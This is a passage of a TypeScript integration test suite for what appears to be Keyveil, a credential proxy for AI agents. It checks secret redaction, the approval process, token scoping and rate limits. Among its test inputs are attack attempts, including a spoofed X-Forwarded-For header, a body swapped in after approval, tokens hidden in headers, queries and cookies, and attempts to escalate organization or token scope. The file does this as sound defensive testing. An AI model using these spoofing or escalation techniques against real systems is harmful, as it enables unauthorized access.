    const leakRefreshToken = 'oauth_super_secret_refresh_11223344';
    const { secret: failingOAuthSecret } = await readJson<{ secret: SecretMetadata }>(
      await adminSession.request('/api/v1/secrets', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          name: 'Failing OAuth2',
          alias: 'failing-oauth2',
          authType: 'oauth2',
          payload: {
            type: 'oauth2',
            accessToken: 'expired_tok_123456',
            refreshToken: leakRefreshToken,
            tokenUrl: `${upstreamBaseUrl}/oauth/token-error`,
            clientId: 'cid-1',
            clientSecret: leakClientSecret,
            expiresAt: new Date(Date.now() - 60_000).toISOString(),
          },
          allowedHosts: [upstreamHost],
        },
      }),
    );
    const { route: failingOAuthRoute } = await readJson<{ route: ProxyRoute }>(
      await adminSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: 'failing-oauth',
          name: 'Failing OAuth',
          secretId: failingOAuthSecret.id,
          upstreamBaseUrl,
          allowedHosts: [upstreamHost],
          allowPrivateUpstream: true,
        },
      }),
    );
    const failingOAuthToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: {
            agentId: primaryAgent.id,
            routeId: failingOAuthRoute.id,
            secretId: failingOAuthSecret.id,
          },
        }),
      )
    ).token;

    const oauthErrRes = await bundle.app.request('/r/failing-oauth/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: failingOAuthToken },
    });
    expect(oauthErrRes.status).toBe(502);
    const oauthErrText = await oauthErrRes.text();
    expect(oauthErrText).not.toContain(leakClientSecret);
    expect(oauthErrText).not.toContain(leakRefreshToken);
    expect(oauthErrText).toContain(REDACTED_MARKER);
    const failingSecretMeta = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request(`/api/v1/secrets/${failingOAuthSecret.id}`),
      )
    ).secret;
    expect(failingSecretMeta.lastError ?? '').not.toContain(leakClientSecret);
    expect(failingSecretMeta.lastError ?? '').not.toContain(leakRefreshToken);

    // 8. HITL Approval Request Body Fingerprint (body-swap attack defeated!)
    const hitlGrant = await readJson<CreateGrantResponse>(
      await adminSession.request('/api/v1/grants', {
        method: 'POST',
        body: { agentId: primaryAgent.id, routeId: openaiRoute.id, secretId: openaiSecret.id },
      }),
    );
    const safeBody = JSON.stringify({ target: 'safe-item-99' });
    const maliciousBody = JSON.stringify({ target: 'DROP-ALL-ITEMS' });

    const req1 = await bundle.app.request('/r/openai/v1/items/99', {
      method: 'DELETE',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: hitlGrant.token,
        'content-type': 'application/json',
      },
      body: safeBody,
    });
    expect(req1.status).toBe(403);
    const { approvalId: bodyBoundApprovalId } = await readJson<{ approvalId: string }>(req1);

    await approverSession.request(`/api/v1/approvals/${bodyBoundApprovalId}/approve`, {
      method: 'POST',
      body: { note: 'Approved only for safe-item-99' },
    });

    // Swapped body with SAME URL + method MUST BE REJECTED!
    const swappedReq = await bundle.app.request('/r/openai/v1/items/99', {
      method: 'DELETE',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: hitlGrant.token,
        'content-type': 'application/json',
      },
      body: maliciousBody,
    });
    expect(swappedReq.status).toBe(403);
    expect((await readJson(swappedReq)).code).toBe('approval_required');

    // Original approved body STILL succeeds!
    const matchingReq = await bundle.app.request('/r/openai/v1/items/99', {
      method: 'DELETE',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: hitlGrant.token,
        'content-type': 'application/json',
      },
      body: safeBody,
    });
    expect(matchingReq.status).toBe(200);
  });

  it('15. enforces right-to-left XFF CIDR checks, exhaustive Control-Plane token scan, POST /api/v1/system/rewrap-keys, login rate limit (429), 2 MiB JSON cap (413), CSP & HSTS, and whoami intersections', async () => {
    // 1. Exhaustive Control-Plane token scan (kvp_ hidden behind fake X-Keyveil-Token, in query, or in cookie!)
    for (const req of [
      bundle.app.request('/api/v1/secrets', {
        headers: {
          [KEYVEIL_HEADERS.TOKEN]: 'decoy-not-a-kvp-token',
          'x-api-key': 'kvp_hidden_behind_decoy_123456',
        },
      }),
      bundle.app.request('/api/v1/secrets?api_key=kvp_hidden_in_query_123456'),
      bundle.app.request('/api/v1/secrets', {
        headers: { cookie: 'keyveil_session=kvp_hidden_in_cookie_123456' },
      }),
    ]) {
      const res = await req;
      expect(res.status).toBe(403);
      expect((await readJson(res)).code).toBe('CONTROL_PLANE_TOKEN_FORBIDDEN');
    }

    // 2. Right-to-left X-Forwarded-For with trustProxy=true + HSTS when cookieSecure=true
    const proxyAwareBundle = createKeyveilApp({
      store,
      publicBaseUrl: 'https://vault.example.com',
      cookieSecure: true,
      trustProxy: true,
      webDistDir,
    });
    const hstsRes = await proxyAwareBundle.app.request('/health');
    expect(hstsRes.headers.get('strict-transport-security')).toContain('max-age=31536000');

    // CSP header on HTML SPA response
    const spaCspRes = await proxyAwareBundle.app.request('/');
    const csp = spaCspRes.headers.get('content-security-policy') ?? '';
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain('https://fonts.googleapis.com');
    expect(csp).toContain('https://fonts.gstatic.com');

    // CIDR-restricted agent tests right-to-left XFF parsing
    const { agent: cidrAgent } = await readJson<{ agent: { id: string } }>(
      await adminSession.request('/api/v1/agents', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          name: 'cidr-pinned-agent',
          trustedCidrs: ['10.0.0.0/8'],
        },
      }),
    );
    const cidrGrant = await readJson<CreateGrantResponse>(
      await adminSession.request('/api/v1/grants', {
        method: 'POST',
        body: {
          agentId: cidrAgent.id,
          routeId: openaiRoute.id,
          secretId: openaiSecret.id,
          allowedMethods: ['GET', 'PUT'], // PUT is NOT in openaiRoute.allowedMethods!
        },
      }),
    );

    // Spoofed leftmost XFF (10.0.0.5) with untrusted rightmost peer (203.0.113.99) -> BLOCKED!
    const spoofedXff = await proxyAwareBundle.app.request('/v1/agent/whoami', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: cidrGrant.token,
        'x-forwarded-for': '10.0.0.5, 203.0.113.99',
      },
    });
    expect(spoofedXff.status).toBe(403);
    expect((await readJson(spoofedXff)).code).toBe('IP_NOT_TRUSTED');

    // Trusted rightmost peer (10.0.0.5) -> ALLOWED, and whoami intersects route ∩ grant methods!
    const validXff = await proxyAwareBundle.app.request('/v1/agent/whoami', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: cidrGrant.token,
        'x-forwarded-for': '203.0.113.99, 10.0.0.5',
      },
    });
    expect(validXff.status).toBe(200);
    const whoamiData = await readJson<{ allowedMethods: string[]; allowedHosts: string[] }>(validXff);
    expect(whoamiData.allowedMethods).toEqual(['GET']); // PUT excluded by route intersection!
    expect(whoamiData.allowedHosts).toEqual([upstreamHost]);

    // 3. POST /api/v1/system/rewrap-keys (admin-only + real v1 -> v2 key ring rotation!)
    const rewrapForbidden = await writerSession.request('/api/v1/system/rewrap-keys', {
      method: 'POST',
    });
    expect(rewrapForbidden.status).toBe(403);

    const k1 = generateMasterKey('v1');
    const k2 = generateMasterKey('v2');
    const rotDbPath = path.join(tmpDir, 'rotate-ring.db');
    const storeV1 = new KeyveilStore({ dbPath: rotDbPath, masterKey: k1 });
    storeV1.setupInitialAdmin({
      email: 'rot@keyveil.local',
      name: 'Rot Admin',
      password: 'RotatePassword!123',
    });
    storeV1.createWebhook({
      name: 'Rot Hook',
      url: 'https://hooks.example.com/events',
      events: ['secret.rotated'],
    });
    storeV1.close();

    // Re-open with rolling ring v2,v1 and re-wrap via HTTP endpoint
    const storeV2 = new KeyveilStore({ dbPath: rotDbPath, masterKey: `${k2},${k1}` });
    try {
      const rotBundle = createKeyveilApp({
        store: storeV2,
        publicBaseUrl: 'http://localhost:4040',
      });
      const loginV2 = await rotBundle.app.request('/api/v1/auth/login', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ email: 'rot@keyveil.local', password: 'RotatePassword!123' }),
      });
      expect(loginV2.status).toBe(200);
      const v2Client = makeSessionClient(
        rotBundle,
        extractSessionCookie(loginV2),
        (await readJson<{ csrfToken: string }>(loginV2)).csrfToken,
      );

      const rewrapRes = await v2Client.request('/api/v1/system/rewrap-keys', { method: 'POST' });
      expect(rewrapRes.status).toBe(200);
      expect(await readJson(rewrapRes)).toMatchObject({
        ok: true,
        rewrappedProjects: 1,
        rewrappedWebhooks: 1,
        activeKeyVersion: 'v2',
      });
    } finally {
      storeV2.close();
    }

    // 4. parseJsonBody 2 MiB size cap -> 413 PAYLOAD_TOO_LARGE
    const hugeJson = JSON.stringify({ name: 'x'.repeat(2 * 1024 * 1024 + 1024) });
    const hugeRes = await bundle.app.request('/api/v1/projects', {
      method: 'POST',
      headers: {
        cookie: adminSession.cookie,
        [KEYVEIL_HEADERS.CSRF_TOKEN]: adminSession.csrfToken,
        'content-type': 'application/json',
      },
      body: hugeJson,
    });
    expect(hugeRes.status).toBe(413);
    expect((await readJson(hugeRes)).code).toBe('PAYLOAD_TOO_LARGE');

    // 5. Login rate limiting (429 after 10 attempts per 5 minutes for same IP+email)
    for (let i = 0; i < 10; i++) {
      const attempt = await bundle.app.request('/api/v1/auth/login', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ email: 'ratelimit@keyveil.local', password: 'wrongpassword' }),
      });
      expect(attempt.status).toBe(401);
    }
    const blockedLogin = await bundle.app.request('/api/v1/auth/login', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ email: 'ratelimit@keyveil.local', password: 'wrongpassword' }),
    });
    expect(blockedLogin.status).toBe(429);
    expect(Number(blockedLogin.headers.get('retry-after'))).toBeGreaterThanOrEqual(1);
    expect((await readJson(blockedLogin)).code).toBe('RATE_LIMIT_EXCEEDED');

    // Final audit chain verification after ALL hardening tests!
    const finalChain = await readJson<AuditChainVerification>(
      await adminSession.request('/api/v1/audit/verify'),
    );
    expect(finalChain.valid).toBe(true);
    expect(finalChain.brokenAtSeq).toBeNull();
  });

  it('16. supports Organizations CRUD, last-org delete guard, and ?organizationId= isolation across projects, secrets, routes & overview', async () => {
    // List organizations (only initial ZHUK org exists)
    const orgsInitial = await readJson<{ organizations: Organization[] }>(
      await adminSession.request('/api/v1/organizations'),
    );
    expect(orgsInitial.organizations).toHaveLength(1);
    expect(orgsInitial.organizations[0]).toMatchObject({
      id: defaultOrganizationId,
      name: 'ZHUK',
    });

    // Cannot delete the last remaining organization -> 400 LAST_ORGANIZATION_REQUIRED
    const deleteLastOrg = await adminSession.request(
      `/api/v1/organizations/${defaultOrganizationId}`,
      { method: 'DELETE' },
    );
    expect(deleteLastOrg.status).toBe(400);
    expect((await readJson(deleteLastOrg)).code).toBe('LAST_ORGANIZATION_REQUIRED');

    // Create second organization + update description
    const createOrgB = await adminSession.request('/api/v1/organizations', {
      method: 'POST',
      body: { name: 'Acme Labs', slug: 'acme-labs', description: 'Second org' },
    });
    expect(createOrgB.status).toBe(201);
    const orgB = (await readJson<{ organization: Organization }>(createOrgB)).organization;
    expect(orgB.slug).toBe('acme-labs');

    const patchOrgB = await adminSession.request(`/api/v1/organizations/${orgB.id}`, {
      method: 'PATCH',
      body: { description: 'Updated Acme Labs description' },
    });
    expect(patchOrgB.status).toBe(200);
    expect((await readJson<{ organization: Organization }>(patchOrgB)).organization.description).toBe(
      'Updated Acme Labs description',
    );

    // Create Project, Secret & Route inside Org B
    const projB = (
      await readJson<{ project: Project }>(
        await adminSession.request('/api/v1/projects', {
          method: 'POST',
          body: { organizationId: orgB.id, name: 'Acme Billing', slug: 'acme-billing' },
        }),
      )
    ).project;
    expect(projB.organizationId).toBe(orgB.id);

    const secretB = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request('/api/v1/secrets', {
          method: 'POST',
          body: {
            projectId: projB.id,
            environment: 'prod',
            name: 'Acme Stripe Key',
            alias: 'acme-stripe',
            provider: 'stripe',
            authType: 'bearer',
            payload: { type: 'bearer', token: 'sk_live_acme_secret_9876543210' },
            allowedHosts: ['api.stripe.com'],
          },
        }),
      )
    ).secret;

    const routeB = (
      await readJson<{ route: ProxyRoute }>(
        await adminSession.request('/api/v1/routes', {
          method: 'POST',
          body: {
            projectId: projB.id,
            environment: 'prod',
            slug: 'acme-stripe-route',
            name: 'Acme Stripe Route',
            secretId: secretB.id,
            upstreamBaseUrl: 'https://api.stripe.com',
            allowedHosts: ['api.stripe.com'],
          },
        }),
      )
    ).route;

    // Verify ?organizationId= filtering across projects, secrets, routes, and overview
    const orgBProjects = (
      await readJson<{ projects: Project[] }>(
        await adminSession.request(`/api/v1/projects?organizationId=${orgB.id}`),
      )
    ).projects;
    expect(orgBProjects.map((p) => p.id)).toEqual([projB.id]);

    const orgBSecrets = (
      await readJson<{ secrets: SecretMetadata[] }>(
        await adminSession.request(`/api/v1/secrets?organizationId=${orgB.id}`),
      )
    ).secrets;
    expect(orgBSecrets.map((s) => s.id)).toEqual([secretB.id]);

    const orgBRoutes = (
      await readJson<{ routes: ProxyRoute[] }>(
        await adminSession.request(`/api/v1/routes?organizationId=${orgB.id}`),
      )
    ).routes;
    expect(orgBRoutes.map((r) => r.id)).toEqual([routeB.id]);

    const globalOverview = await readJson<DashboardOverview>(
      await adminSession.request('/api/v1/overview'),
    );
    expect(globalOverview.counts.organizations).toBe(2);

    const orgBOverview = await readJson<DashboardOverview>(
      await adminSession.request(`/api/v1/overview?organizationId=${orgB.id}`),
    );
    expect(orgBOverview.counts.organizations).toBe(1);
    expect(orgBOverview.counts.projects).toBe(1);
    expect(orgBOverview.counts.secrets).toBe(1);
    expect(orgBOverview.counts.routes).toBe(1);

    // Clean up Org B at the end of test 17 — keep Org B alive for test 17's org-scoped kvo_ tests!
  });

  it('17. enforces Operator Access Tokens (kvo_...) dual auth without CSRF, strict allowedOrgIds scoping, 0ms revocation, and bidirectional 403 Data-Plane rejection', async () => {
    const orgs = (
      await readJson<{ organizations: Organization[] }>(
        await adminSession.request('/api/v1/organizations'),
      )
    ).organizations;
    const orgA = orgs.find((o) => o.id === defaultOrganizationId)!;
    const orgB = orgs.find((o) => o.slug === 'acme-labs')!;
    expect(orgB).toBeTruthy();

    // 1. Mint unrestricted Operator Access Token (`kvo_...`)
    const mintRes = await adminSession.request('/api/v1/operator-tokens', {
      method: 'POST',
      body: { name: 'MacBook Pro — Keyveil App' },
    });
    expect(mintRes.status).toBe(201);
    const createdOp = await readJson<CreateOperatorTokenResponse>(mintRes);
    expect(createdOp.token.startsWith('kvo_')).toBe(true);
    expect(createdOp.operatorToken.allowedOrgIds).toBeNull();

    // 2. Verify GET /api/v1/auth/status with Authorization: Bearer kvo_...
    const statusWithKvo = await bundle.app.request('/api/v1/auth/status', {
      headers: { authorization: `Bearer ${createdOp.token}` },
    });
    expect(statusWithKvo.status).toBe(200);
    expect(await readJson(statusWithKvo)).toMatchObject({
      initialized: true,
      authenticated: true,
      authMethod: 'operator_token',
      csrfToken: null,
      allowedOrgIds: null,
      user: { email: 'admin@keyveil.local', role: 'admin' },
    });

    // 3. State-changing Control Plane calls with kvo_... succeed WITHOUT CSRF header (both Bearer and X-Keyveil-Operator-Token!)
    const projViaBearer = await bundle.app.request('/api/v1/projects', {
      method: 'POST',
      headers: {
        authorization: `Bearer ${createdOp.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ organizationId: orgB.id, name: 'CLI Created Project' }),
    });
    expect(projViaBearer.status).toBe(201);
    const cliCreatedProj = (await readJson<{ project: { id: string } }>(projViaBearer)).project;

    // Project-scoped grant filtering isolates grants cleanly per project
    const defaultProjGrants = (
      await readJson<{ grants: Array<{ id: string }> }>(
        await adminSession.request(`/api/v1/grants?projectId=${defaultProjectId}`),
      )
    ).grants;
    expect(defaultProjGrants.length).toBeGreaterThanOrEqual(1);
    const emptyProjGrants = (
      await readJson<{ grants: Array<{ id: string }> }>(
        await adminSession.request(`/api/v1/grants?projectId=${cliCreatedProj.id}`),
      )
    ).grants;
    expect(emptyProjGrants).toEqual([]);

    // Project-scoped GET /api/v1/overview?projectId=... isolates sibling projects & populates scope + globalCounts
    const cliProjOverview = await readJson<DashboardOverview>(
      await adminSession.request(
        `/api/v1/overview?organizationId=${orgB.id}&projectId=${cliCreatedProj.id}`,
      ),
    );
    expect(cliProjOverview.scope).toEqual({
      organizationId: orgB.id,
      projectId: cliCreatedProj.id,
      projectName: 'CLI Created Project',
    });
    expect(cliProjOverview.counts.organizations).toBe(1);
    expect(cliProjOverview.counts.projects).toBe(1);
    expect(cliProjOverview.counts.secrets).toBe(0);
    expect(cliProjOverview.counts.routes).toBe(0);
    expect(cliProjOverview.traffic24h.totalRequests).toBe(0);
    expect(cliProjOverview.globalCounts).toBeDefined();
    expect(cliProjOverview.globalCounts!.organizations).toBe(2);
    expect(cliProjOverview.globalCounts!.projects).toBeGreaterThanOrEqual(3);
    expect(cliProjOverview.globalCounts!.auditEntries).toBeGreaterThan(0);

    const defaultProjOverview = await readJson<DashboardOverview>(
      await adminSession.request(`/api/v1/overview?projectId=${defaultProjectId}`),
    );
    expect(defaultProjOverview.scope?.projectId).toBe(defaultProjectId);
    expect(defaultProjOverview.scope?.organizationId).toBe(defaultOrganizationId);
    expect(defaultProjOverview.counts.secrets).toBeGreaterThanOrEqual(1);
    expect(defaultProjOverview.traffic24h.totalRequests).toBeGreaterThanOrEqual(1);

    const patchViaHeader = await bundle.app.request(`/api/v1/organizations/${orgB.id}`, {
      method: 'PATCH',
      headers: {
        [KEYVEIL_HEADERS.OPERATOR_TOKEN]: createdOp.token,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ description: 'Edited via X-Keyveil-Operator-Token' }),
    });
    expect(patchViaHeader.status).toBe(200);

    // 4. BIDIRECTIONAL SPLIT: kvo_... MUST be rejected 403 on ALL Data Plane endpoints!
    for (const dataPlaneReq of [
      bundle.app.request('/r/openai/v1/echo', {
        headers: { authorization: `Bearer ${createdOp.token}` },
      }),
      bundle.app.request('/r/openai/v1/echo', {
        headers: { [KEYVEIL_HEADERS.TOKEN]: createdOp.token },
      }),
      bundle.app.request('/v1/proxy', {
        headers: {
          [KEYVEIL_HEADERS.OPERATOR_TOKEN]: createdOp.token,
          [KEYVEIL_HEADERS.TARGET_URL]: `${upstreamBaseUrl}/v1/echo`,
        },
      }),
      bundle.app.request(`/v1/agent/whoami?token=${createdOp.token}`),
      bundle.app.request('/v1/agent/whoami', {
        headers: { authorization: `Bearer ${createdOp.token}` },
      }),
    ]) {
      const res = await dataPlaneReq;
      expect(res.status).toBe(403);
      expect(res.headers.get('content-type')).toContain('application/problem+json');
      expect((await readJson(res)).code).toBe('OPERATOR_TOKEN_FORBIDDEN_ON_DATA_PLANE');
    }

    const opRejectAudit = await readJson<{ entries: Array<{ action: string }> }>(
      await adminSession.request('/api/v1/audit?q=operator_token_rejected'),
    );
    expect(opRejectAudit.entries.length).toBeGreaterThanOrEqual(5);

    // 5. Mint org-scoped Operator Token restricted ONLY to orgB
    const scopedMint = await adminSession.request('/api/v1/operator-tokens', {
      method: 'POST',
      body: { name: 'Acme-Only CI Token', allowedOrgIds: [orgB.id] },
    });
    expect(scopedMint.status).toBe(201);
    const scopedOp = await readJson<CreateOperatorTokenResponse>(scopedMint);
    expect(scopedOp.operatorToken.allowedOrgIds).toEqual([orgB.id]);

    // Scoped token sees ONLY orgB
    const scopedOrgs = (
      await readJson<{ organizations: Organization[] }>(
        await bundle.app.request('/api/v1/organizations', {
          headers: { authorization: `Bearer ${scopedOp.token}` },
        }),
      )
    ).organizations;
    expect(scopedOrgs.map((o) => o.id)).toEqual([orgB.id]);

    // Scoped token CANNOT access orgA resources, create/delete orgs, manage users/system, or escalate token scope!
    const forbiddenScopedCalls = [
      bundle.app.request(`/api/v1/projects?organizationId=${orgA.id}`, {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request(`/api/v1/grants?projectId=${defaultProjectId}`, {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request(`/api/v1/overview?projectId=${defaultProjectId}`, {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request(`/api/v1/overview?organizationId=${orgA.id}`, {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request(`/api/v1/secrets/${openaiSecret.id}`, {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request(`/api/v1/organizations/${orgA.id}`, {
        method: 'PATCH',
        headers: {
          authorization: `Bearer ${scopedOp.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name: 'Hijacked Org A' }),
      }),
      bundle.app.request('/api/v1/organizations', {
        method: 'POST',
        headers: {
          authorization: `Bearer ${scopedOp.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name: 'Shadow Org' }),
      }),
      bundle.app.request(`/api/v1/organizations/${orgB.id}`, {
        method: 'DELETE',
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      bundle.app.request('/api/v1/system', {
        method: 'PATCH',
        headers: {
          authorization: `Bearer ${scopedOp.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ globalKillSwitch: true }),
      }),
      bundle.app.request('/api/v1/users', {
        headers: { authorization: `Bearer ${scopedOp.token}` },
      }),
      // Scope escalation attempts: minting unrestricted OR wider-org operator token
      bundle.app.request('/api/v1/operator-tokens', {
        method: 'POST',
        headers: {
          authorization: `Bearer ${scopedOp.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name: 'Escalated Unrestricted', allowedOrgIds: null }),
      }),
      bundle.app.request('/api/v1/operator-tokens', {
        method: 'POST',
        headers: {
          authorization: `Bearer ${scopedOp.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name: 'Escalated Multi-Org', allowedOrgIds: [orgA.id, orgB.id] }),
      }),
    ];

    for (const reqPromise of forbiddenScopedCalls) {
      const res = await reqPromise;
      expect(res.status).toBe(403);
      expect((await readJson(res)).code).toBe('ORG_SCOPE_FORBIDDEN');
    }

    // Scoped token CAN access overview for projects inside its allowed org (with globalCounts scoped to orgB)
    const scopedOverviewRes = await bundle.app.request(
      `/api/v1/overview?projectId=${cliCreatedProj.id}`,
      { headers: { authorization: `Bearer ${scopedOp.token}` } },
    );
    expect(scopedOverviewRes.status).toBe(200);
    const scopedOverview = await readJson<DashboardOverview>(scopedOverviewRes);
    expect(scopedOverview.scope).toEqual({
      organizationId: orgB.id,
      projectId: cliCreatedProj.id,
      projectName: 'CLI Created Project',
    });
    expect(scopedOverview.globalCounts?.organizations).toBe(1);
    expect(scopedOverview.globalCounts?.projects).toBe(2);

    // Scoped token CAN mint a token with a valid subset of its allowedOrgIds
    const subTokenRes = await bundle.app.request('/api/v1/operator-tokens', {
      method: 'POST',
      headers: {
        authorization: `Bearer ${scopedOp.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ name: 'Acme Sub-Token', allowedOrgIds: [orgB.id] }),
    });
    expect(subTokenRes.status).toBe(201);

    // 6. 0ms Instant Operator Token Revocation
    const listTokensRes = await adminSession.request('/api/v1/operator-tokens');
    expect(listTokensRes.status).toBe(200);
    const listedTokens = (await readJson<{ operatorTokens: OperatorToken[] }>(listTokensRes))
      .operatorTokens;
    expect(listedTokens.length).toBeGreaterThanOrEqual(3);

    const revokeOpRes = await adminSession.request(
      `/api/v1/operator-tokens/${createdOp.operatorToken.id}/revoke`,
      { method: 'POST' },
    );
    expect(revokeOpRes.status).toBe(200);
    expect(
      (await readJson<{ operatorToken: OperatorToken }>(revokeOpRes)).operatorToken.revokedAt,
    ).toBeTruthy();

    // Very next call with revoked kvo_... token fails immediately with 401
    const afterRevoke = await bundle.app.request('/api/v1/organizations', {
      headers: { authorization: `Bearer ${createdOp.token}` },
    });
    expect(afterRevoke.status).toBe(401);
    expect((await readJson(afterRevoke)).code).toBe('INVALID_OPERATOR_TOKEN');

    // auth/status with revoked kvo_... returns authenticated: false cleanly
    const revokedStatus = await readJson(
      await bundle.app.request('/api/v1/auth/status', {
        headers: { authorization: `Bearer ${createdOp.token}` },
      }),
    );
    expect(revokedStatus.authenticated).toBe(false);

    // Delete non-last org succeeds cleanly
    const delOrgB = await adminSession.request(`/api/v1/organizations/${orgB.id}`, {
      method: 'DELETE',
    });
    expect(delOrgB.status).toBe(200);

    // Final SHA-256 hash-chain integrity check across ALL audit events
    const chain = await readJson<AuditChainVerification>(
      await adminSession.request('/api/v1/audit/verify'),
    );
    expect(chain.valid).toBe(true);
    expect(chain.brokenAtSeq).toBeNull();
  });

  it('18. streams real-time SSE events (/api/v1/events/stream) with auth enforcement, live proxy.hit & system.changed delivery, strict org isolation, and subscriber cap', async () => {
    // Mint a fresh active grant for live proxy hit testing
    const liveGrant = await readJson<CreateGrantResponse>(
      await adminSession.request('/api/v1/grants', {
        method: 'POST',
        body: { agentId: primaryAgent.id, routeId: openaiRoute.id, secretId: openaiSecret.id },
      }),
    );

    // 1. Auth & Hard Control-Plane / Data-Plane Split checks on /api/v1/events/stream
    const unauthSse = await bundle.app.request('/api/v1/events/stream');
    expect(unauthSse.status).toBe(401);
    expect((await readJson(unauthSse)).code).toBe('UNAUTHORIZED');

    const kvpSseBearer = await bundle.app.request('/api/v1/events/stream', {
      headers: { authorization: `Bearer ${liveGrant.token}` },
    });
    expect(kvpSseBearer.status).toBe(403);
    expect((await readJson(kvpSseBearer)).code).toBe('CONTROL_PLANE_TOKEN_FORBIDDEN');

    const kvpSseHeader = await bundle.app.request('/api/v1/events/stream', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: liveGrant.token },
    });
    expect(kvpSseHeader.status).toBe(403);
    expect((await readJson(kvpSseHeader)).code).toBe('CONTROL_PLANE_TOKEN_FORBIDDEN');

    const honeySse = await bundle.app.request('/api/v1/events/stream', {
      headers: { authorization: 'Bearer kvp_honey_0000111122223333' },
    });
    expect(honeySse.status).toBe(403);
    expect((await readJson(honeySse)).code).toBe('HONEY_TOKEN_TRIGGERED');

    const invalidKvoSse = await bundle.app.request('/api/v1/events/stream', {
      headers: { authorization: 'Bearer kvo_invalid_token_12345' },
    });
    expect(invalidKvoSse.status).toBe(401);
    expect((await readJson(invalidKvoSse)).code).toBe('INVALID_OPERATOR_TOKEN');

    // 2. Authenticated browser session SSE stream receives immediate `connected`, live `proxy.hit`, and `system.changed`
    const sessionAbort = new AbortController();
    const sessionSseRes = await bundle.app.request(
      new Request('http://localhost/api/v1/events/stream', {
        headers: { cookie: adminSession.cookie },
        signal: sessionAbort.signal,
      }),
    );
    expect(sessionSseRes.status).toBe(200);
    expect(sessionSseRes.headers.get('content-type')).toContain('text/event-stream');
    expect(sessionSseRes.headers.get('cache-control')).toBe('no-cache, no-transform');
    expect(sessionSseRes.headers.get('x-accel-buffering')).toBe('no');
    expect(bundle.liveEvents.subscriberCount).toBe(1);

    const sessionSse = createSseReader(sessionSseRes);
    try {
      const firstEvent = await sessionSse.nextEvent();
      expect(firstEvent.type).toBe('connected');
      expect(typeof firstEvent.timestamp).toBe('string');

      // Fire a real proxy hit on /r/openai/v1/echo
      const proxyRes = await bundle.app.request('/r/openai/v1/echo', {
        headers: { [KEYVEIL_HEADERS.TOKEN]: liveGrant.token },
      });
      expect(proxyRes.status).toBe(200);

      const hitEvent = await sessionSse.nextEvent();
      expect(hitEvent.type).toBe('proxy.hit');
      expect(hitEvent.organizationId).toBe(defaultOrganizationId);
      expect(hitEvent.projectId).toBe(defaultProjectId);
      expect(hitEvent.auditEntry).toBeTruthy();
      expect(hitEvent.auditEntry?.decision).toBe('allow');
      expect(hitEvent.auditEntry?.statusCode).toBe(200);
      expect(hitEvent.summary).toMatchObject({
        decision: 'allow',
        statusCode: 200,
        targetHost: upstreamHost,
        targetPath: '/v1/echo',
        actorLabel: primaryAgent.name,
        redactionsCount: 0,
      });
      // Zero plaintext leakage invariant on live events!
      expect(JSON.stringify(hitEvent)).not.toContain(realOpenAiKey);

      // Toggle globalKillSwitch on and off -> receives system.changed with globalKillSwitch summary
      const ksOn = await adminSession.request('/api/v1/system', {
        method: 'PATCH',
        body: { globalKillSwitch: true },
      });
      expect(ksOn.status).toBe(200);
      const ksOnEvent = await sessionSse.nextEvent();
      expect(ksOnEvent.type).toBe('system.changed');
      expect(ksOnEvent.organizationId).toBeNull();
      expect(ksOnEvent.summary?.globalKillSwitch).toBe(true);

      const ksOff = await adminSession.request('/api/v1/system', {
        method: 'PATCH',
        body: { globalKillSwitch: false },
      });
      expect(ksOff.status).toBe(200);
      const ksOffEvent = await sessionSse.nextEvent();
      expect(ksOffEvent.type).toBe('system.changed');
      expect(ksOffEvent.summary?.globalKillSwitch).toBe(false);
    } finally {
      sessionAbort.abort();
      await sessionSse.close();
    }
    expect(bundle.liveEvents.subscriberCount).toBe(0);

    // 3. Strict Org Isolation for org-scoped `kvo_...` SSE stream
    const orgA = (
      await readJson<{ organization: Organization }>(
        await adminSession.request('/api/v1/organizations', {
          method: 'POST',
          body: { name: 'Live Stream Org A', slug: 'live-org-a' },
        }),
      )
    ).organization;
    const orgB = (
      await readJson<{ organization: Organization }>(
        await adminSession.request('/api/v1/organizations', {
          method: 'POST',
          body: { name: 'Live Stream Org B', slug: 'live-org-b' },
        }),
      )
    ).organization;

    const scopedOpA = await readJson<CreateOperatorTokenResponse>(
      await adminSession.request('/api/v1/operator-tokens', {
        method: 'POST',
        body: { name: 'Live SSE Org A Only', allowedOrgIds: [orgA.id] },
      }),
    );

    const scopedAbort = new AbortController();
    const scopedSseRes = await bundle.app.request(
      new Request('http://localhost/api/v1/events/stream', {
        headers: { authorization: `Bearer ${scopedOpA.token}` },
        signal: scopedAbort.signal,
      }),
    );
    expect(scopedSseRes.status).toBe(200);
